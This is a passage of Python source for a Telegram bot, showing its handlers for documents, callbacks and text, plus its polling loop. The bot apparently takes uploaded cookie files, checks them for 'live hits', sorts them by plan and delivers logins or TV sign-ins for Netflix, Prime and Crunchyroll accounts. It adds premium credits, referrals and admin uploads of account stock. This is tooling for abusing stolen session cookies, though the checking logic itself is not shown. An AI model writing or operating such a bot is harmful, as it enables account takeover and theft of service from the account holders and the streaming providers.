    if st.get("mode") == "admin_upload_prime" and is_admin(user_id):
        with state_lock:
            pending_state.pop(user_id, None)
        mid = send_message(chat_id, "📥 <b>Downloading prime file…</b>") or 0
        raw = download_file(doc["file_id"])
        if not raw:
            edit_message(chat_id, mid, "❌ download failed")
            return
        threading.Thread(target=admin_upload_prime,
                         args=(chat_id, user_id, raw, fname), daemon=True).start()
        return

    if st.get("mode") == "admin_upload_cr" and is_admin(user_id):
        with state_lock:
            pending_state.pop(user_id, None)
        mid = send_message(chat_id, "📥 <b>Downloading crunchyroll file…</b>") or 0
        raw = download_file(doc["file_id"])
        if not raw:
            edit_message(chat_id, mid, "❌ download failed")
            return
        threading.Thread(target=admin_upload_cr,
                         args=(chat_id, user_id, raw, fname), daemon=True).start()
        return

    if st.get("mode") in ("purify", "split"):
        with state_lock:
            pending_state.pop(user_id, None)
        mode = st["mode"]
        raw = download_file(doc["file_id"])
        if not raw:
            send_message(chat_id, "❌ Download failed.", reply_markup=main_menu_inline(user_id))
            return
        if mode == "purify":
            spawn_job("purify", chat_id, user_id, 0, run_purify_job, raw, fname)
        else:
            spawn_job("split", chat_id, user_id, 0, run_split_job, raw, fname)
        return

    to_store = st.get("mode") == "admin_upload" and is_admin(user_id)
    if to_store:
        with state_lock:
            pending_state.pop(user_id, None)

    if st.get("mode") == "check":
        with state_lock:
            pending_state.pop(user_id, None)

    if not to_store and not st.get("mode"):
        if _job_is_running(user_id):
            send_message(chat_id, "⏳ <b>Job running.</b> Send /cancel", reply_markup=main_menu_inline(user_id))
            return
        raw = download_file(doc["file_id"])
        if not raw:
            send_message(chat_id, "❌ Download failed.")
            return
        with jobs_lock:
            user_jobs[user_id] = {"done": True, "cancel": False, "raw": raw, "fname": fname}
        send_message(
            chat_id,
            f"📎 <b>{strip_surrogates(fname)}</b> received.\nWhat do you want to do?",
            reply_markup=kb([
                [ibtn("🔑 Check", "doc_check", style="primary"),
                 ibtn("✨ Purify", "doc_purify", style="primary")],
                [ibtn("✂️ Split by Plan", "doc_split", style="primary")],
                [ibtn("❌ Cancel", "cancel_action", style="danger")],
            ]),
        )
        return

    if _job_is_running(user_id):
        send_message(chat_id, "⏳ <b>Job running.</b> Send /cancel", reply_markup=main_menu_inline(user_id))
        return

    with hits_lock:
        live_hits[user_id] = []

    status_mid = send_message(chat_id, "📥 <b>Downloading…</b>") or 0
    raw = download_file(doc["file_id"])
    if not raw:
        edit_message(chat_id, status_mid, "❌ Download failed",
                     reply_markup=main_menu_inline(user_id))
        return

    _check_usernames[user_id] = username
    spawn_job("check", chat_id, user_id, status_mid, run_check_job, raw, fname, status_mid, to_store)


def handle_callback(cq):
    cq_id = cq["id"]
    data = cq.get("data") or ""
    msg = cq.get("message") or {}
    chat_id = msg.get("chat", {}).get("id")
    user_id = cq.get("from", {}).get("id")
    if not chat_id or not user_id:
        answer_callback(cq_id)
        return
    answer_callback(cq_id)

    if data.startswith("menu:"):
        act = data.split(":", 1)[1]
        if act == "main":
            dismiss_reply_kb(chat_id)
            send_start_card(chat_id, nf_status_card(user_id), reply_markup=main_menu_inline(user_id))
            return
        if act == "check":
            handle_check_start(chat_id, user_id)
            return
        if act == "purify":
            handle_purify_start(chat_id, user_id)
            return
        if act == "split":
            handle_split_start(chat_id, user_id)
            return
        if act == "tvlogin":
            handle_tv_login_start(chat_id, user_id)
            return
        if act == "primetv":
            start_prime_tv_wait(chat_id, user_id)
            return
        if act == "crtv":
            start_cr_tv_wait(chat_id, user_id)
            return
        if act.startswith("get:"):
            plan = act.split(":", 1)[1]
            threading.Thread(target=handle_get_plan_direct,
                             args=(chat_id, user_id, plan, ""), daemon=True).start()
            return
        if act == "stats":
            handle_my_stats(chat_id, user_id)
            return
        if act == "premium":
            handle_premium_info(chat_id, user_id)
            return
        if act == "referral":
            handle_referral(chat_id, user_id)
            return
        if act == "claim":
            handle_claim_referral(chat_id, user_id)
            return
        if act == "help":
            handle_help(chat_id, user_id)
            return
        if act == "admin":
            handle_admin_panel(chat_id, user_id)
            return
        return

    if data.startswith("adm:"):
        if not is_admin(user_id):
            send_message(chat_id, "⛔ Admin only.")
            return
        act = data.split(":", 1)[1]
        if act == "upload_nf":
            handle_admin_upload_prompt(chat_id, user_id)
            return
        if act == "stats_nf":
            send_message(chat_id, store_stats(), reply_markup=admin_menu_inline())
            return
        if act == "upload_prime":
            handle_prime_upload_prompt(chat_id, user_id)
            return
        if act == "stats_prime":
            send_message(chat_id, prime_stats(), reply_markup=admin_menu_inline())
            return
        if act == "upload_cr":
            handle_cr_upload_prompt(chat_id, user_id)
            return
        if act == "stats_cr":
            send_message(chat_id, cr_stats(), reply_markup=admin_menu_inline())
            return
        if act == "broadcast":
            send_message(chat_id, "📣 Broadcast is available via /broadcast in chat.",
                         reply_markup=admin_menu_inline())
            return
        if act == "clear_nf":
            handle_clear_store(chat_id, user_id)
            return
        if act == "clear_prime":
            handle_prime_clear(chat_id, user_id)
            return
        if act == "clear_cr":
            handle_cr_clear(chat_id, user_id)
            return
        return

    if data in ("cancel_action", "cancel_tv"):
        with state_lock:
            pending_state.pop(user_id, None)
        if data == "cancel_tv":
            send_message(chat_id, "❌ <b>TV login cancelled.</b>", reply_markup=main_menu_inline(user_id))
        else:
            handle_cancel(chat_id, user_id)
        return

    if data == "fj_verify":
        missing = check_force_join(user_id)
        if missing:
            names = "\n".join("• " + ch["name"] for ch in missing)
            send_message(chat_id, f"🔒 <b>Still missing channels</b>\n<blockquote>{names}</blockquote>",
                         reply_markup=join_gate_kb())
        else:
            dismiss_reply_kb(chat_id)
            send_start_card(chat_id, nf_status_card(user_id), reply_markup=main_menu_inline(user_id))
        return

    if data == "live_hits":
        handle_live_hits(chat_id, user_id)
        return
    if data == "gen_links_batch":
        threading.Thread(target=gen_links_for_results, args=(chat_id, user_id), daemon=True).start()
        return
    if data == "all_hits_txt":
        send_all_hits_txt(chat_id, user_id)
        return
    if data.startswith("plan_txt:"):
        send_plan_txt(chat_id, user_id, data.split(":", 1)[1])
        return
    if data.startswith("login:"):
        plan = data.split(":", 1)[1]
        threading.Thread(target=deliver_login, args=(chat_id, user_id, plan, ""), daemon=True).start()
        return
    if data.startswith("tvplan:"):
        start_tv_wait(chat_id, user_id, data.split(":", 1)[1])
        return

    if data in ("doc_check", "doc_purify", "doc_split"):
        with jobs_lock:
            job = user_jobs.get(user_id) or {}
        raw = job.get("raw")
        fname = job.get("fname", "cookies.txt")
        if not raw:
            send_message(chat_id, "❌ File expired. Please send it again.")
            return
        with jobs_lock:
            user_jobs[user_id] = {"done": True, "cancel": False, "raw": raw, "fname": fname}
        with hits_lock:
            live_hits[user_id] = []
        if data == "doc_check":
            status_mid = send_message(chat_id, "📥 <b>Starting check…</b>") or 0
            spawn_job("check", chat_id, user_id, status_mid, run_check_job, raw, fname, status_mid, False)
        elif data == "doc_purify":
            spawn_job("purify", chat_id, user_id, 0, run_purify_job, raw, fname)
        else:
            spawn_job("split", chat_id, user_id, 0, run_split_job, raw, fname)
        return


# ═══════════════════ POLLING LOOP ═══════════════════
def _parse_start_payload(text: str):
    t = (text or "").strip()
    if not t.startswith("/start"):
        return False, None
    parts = t.split(maxsplit=1)
    if len(parts) < 2:
        return True, None
    arg = parts[1].strip()
    m = re.match(r"ref(\d+)$", arg)
    if m:
        return True, int(m.group(1))
    if arg.isdigit():
        return True, int(arg)
    return True, None


def handle_text_message(msg):
    text = msg.get("text") or ""
    chat_id = msg["chat"]["id"]
    user_id = msg["from"]["id"]
    username = msg.get("from", {}).get("username", "")
    full_name = ((msg.get("from", {}).get("first_name") or "") + " " +
                 (msg.get("from", {}).get("last_name") or "")).strip()

    is_start, ref = _parse_start_payload(text)
    if is_start:
        if not user_gate(chat_id, user_id, username, full_name):
            return
        handle_start(chat_id, user_id, ref)
        return

    if text.startswith("/cancel"):
        handle_cancel(chat_id, user_id)
        return

    if text.startswith("/unban"):
        if not is_admin(user_id):
            return
        parts = text.split()
        if len(parts) < 2:
            send_message(chat_id, "Usage: <code>/unban &lt;user_id&gt;</code>",
                         reply_markup=admin_menu_inline())
            return
        arg = parts[1].strip()
        if not arg.lstrip("-").isdigit():
            send_message(chat_id, "❌ Invalid user ID.",
                         reply_markup=admin_menu_inline())
            return
        target = int(arg)
        existed = unban_user(target, by=f"admin:{user_id}")
        if existed:
            send_message(chat_id, f"✅ User <code>{target}</code> unbanned.",
                         reply_markup=admin_menu_inline())
        else:
            send_message(chat_id, f"ℹ️ User <code>{target}</code> is not banned.",
                         reply_markup=admin_menu_inline())
        return

    if text.startswith("/addpremium"):
        parts = text.split()
        if len(parts) >= 2 and is_admin(user_id):
            try:
                uid = int(parts[1])
                set_premium(uid, True)
                send_message(chat_id, f"⭐ Premium activated for <code>{uid}</code>",
                             reply_markup=admin_menu_inline())
            except Exception:
                send_message(chat_id, "Usage: /addpremium &lt;uid&gt;")
        return

    if text.startswith("/rmpremium"):
        parts = text.split()
        if len(parts) >= 2 and is_admin(user_id):
            try:
                uid = int(parts[1])
                set_premium(uid, False)
                send_message(chat_id, f"⭐ Premium removed for <code>{uid}</code>",
                             reply_markup=admin_menu_inline())
            except Exception:
                send_message(chat_id, "Usage: /rmpremium &lt;uid&gt;")
        return

    if text.startswith("/addchecks"):
        parts = text.split()
        if len(parts) >= 3 and is_admin(user_id):
            try:
                uid = int(parts[1])
                n = int(parts[2])
                add_checks(uid, n)
                send_message(chat_id, f"✅ Added <b>{n}</b> checks to <code>{uid}</code>",
                             reply_markup=admin_menu_inline())
            except Exception:
                send_message(chat_id, "Usage: /addchecks &lt;uid&gt; &lt;n&gt;")
        return

    with state_lock:
        st = pending_state.get(user_id) or {}
    if st.get("mode") == "tv_code":
        code = re.sub(r"[^A-Za-z0-9]", "", text)
        if 4 <= len(code) <= 12:
            handle_tv_code(chat_id, user_id, code, username=username)
        else:
            send_message(chat_id, "❌ Send a valid TV code like <code>5483-4792</code>.")
        return

    if st.get("mode") == "prime_tv_code":
        code = re.sub(r"[^A-Za-z0-9]", "", text).upper()
        if 4 <= len(code) <= 12:
            handle_prime_tv_code(chat_id, user_id, code, username=username)
        else:
            send_message(chat_id, "❌ Send the 6-character Prime TV code.")
        return

    if st.get("mode") == "cr_tv_code":
        code = re.sub(r"[^A-Za-z0-9]", "", text).upper()
        if 6 <= len(code) <= 10:
            handle_cr_tv_code(chat_id, user_id, code, username=username)
        else:
            send_message(chat_id, "❌ Send the Crunchyroll TV code shown on your TV.")
        return

    if text.startswith("/"):
        return
    send_start_card(chat_id, nf_status_card(user_id), reply_markup=main_menu_inline(user_id))


def handle_photo_proof(msg):
    chat_id = msg["chat"]["id"]
    user_id = msg["from"]["id"]
    username = msg.get("from", {}).get("username", "")
    full_name = ((msg.get("from", {}).get("first_name") or "") + " " +
                 (msg.get("from", {}).get("last_name") or "")).strip()

    with state_lock:
        st = pending_state.get(user_id) or {}
    if st.get("mode") != "await_proof":
        send_message(chat_id, "No proof is expected right now.")
        return

    photos = msg.get("photo") or []
    if not photos:
        return
    file_id = photos[-1].get("file_id")
    if not file_id:
        send_message(chat_id, "❌ Invalid photo. Send it again.")
        return

    kind = st.get("proof_kind") or "netflix_login"
    meta = st.get("meta") or {}

    forward_proof_to_channel(
        uid=user_id,
        username=username,
        full_name=full_name,
        photo_file_id=file_id,
        meta=meta,
        kind=kind,
    )

    with state_lock:
        pending_state.pop(user_id, None)

    send_message(
        chat_id,
        "✅ <b>Proof received.</b>\n<blockquote>Thanks — you're all set.</blockquote>",
        reply_markup=main_menu_inline(user_id),
    )


def poll_loop():
    offset = None
    log.info("Bot started (inline menu + start media: %s)", bool(START_MEDIA))
    while True:
        try:
            payload = {"timeout": 30}
            if offset is not None:
                payload["offset"] = offset
            j = api("getUpdates", payload, timeout=60)
            if not j.get("ok"):
                time.sleep(2)
                continue
            for upd in j.get("result") or []:
                offset = upd["update_id"] + 1
                try:
                    if "callback_query" in upd:
                        handle_callback(upd["callback_query"])
                    elif "message" in upd:
                        m = upd["message"]
                        if m.get("document"):
                            handle_document(m)
                        elif m.get("photo"):
                            handle_photo_proof(m)
                        elif m.get("text"):
                            handle_text_message(m)
                except Exception:
                    log.exception("update error")
        except Exception:
            log.exception("poll loop error")
            time.sleep(2)


def main():
    poll_loop()


if __name__ == "__main__":
    main()
